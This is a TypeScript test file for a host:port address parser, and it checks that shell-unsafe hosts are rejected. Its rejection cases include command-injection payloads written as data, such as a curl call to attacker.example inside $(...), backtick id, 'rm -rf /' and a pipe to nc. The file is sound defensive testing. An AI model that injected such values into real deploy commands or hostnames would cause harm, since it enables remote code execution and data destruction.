import { DirectAddress } from "./direct-address";

const parseDirectAddress = (address: string) => {
  const parsed = DirectAddress.create(address);
  return { host: parsed.host, port: parsed.port };
};

describe("parseDirectAddress", () => {
  test.each([
    ["gateway.internal:8443", "gateway.internal", 8443],
    ["gateway-1.corp.example.com:8443", "gateway-1.corp.example.com", 8443],
    ["10.0.4.7:8443", "10.0.4.7", 8443],
    ["[fd00::1]:8443", "fd00::1", 8443],
    ["localhost:8443", "localhost", 8443],
    ["gw.internal.:8443", "gw.internal.", 8443],
    ["gw.internal:1", "gw.internal", 1],
    ["gw.internal:65535", "gw.internal", 65535]
  ])("accepts %s", (address, host, port) => {
    expect(parseDirectAddress(address)).toEqual({ host, port });
  });

  // These reach copy-and-run deploy commands, and the URL parser alone accepts every one of them.
  /* eslint-disable no-template-curly-in-string -- ${IFS} is literal payload text, not interpolation */
  test.each([
    "$(curl${IFS}attacker.example).x:8443",
    "foo$(curl${IFS}evil):8443",
    "foo`id`:8443",
    "$(id):8443",
    "gw;rm -rf /:8443",
    "gw&&curl x:8443",
    "gw|nc x 1:8443",
    "-leading.example.com:8443",
    "trailing-.example.com:8443",
    "under_score.example.com:8443"
  ])("rejects the shell-unsafe host in %s", (address) => {
    expect(() => parseDirectAddress(address)).toThrow();
  });
  /* eslint-enable no-template-curly-in-string */

  test.each([
    "gateway.internal",
    "gw.internal:0",
    "gw.internal:99999",
    ":8443",
    "gw.internal:8443/x",
    "gw.internal:8443?a=b"
  ])("rejects the malformed address %s", (address) => {
    expect(() => parseDirectAddress(address)).toThrow();
  });

  test("never echoes the address, which can arrive shaped like a connection string", () => {
    let message = "";
    try {
      parseDirectAddress("user:hunter2@example.com:8443");
    } catch (err) {
      message = err instanceof Error ? err.message : String(err);
    }
    expect(message).not.toBe("");
    expect(message).not.toContain("hunter2");
  });
});
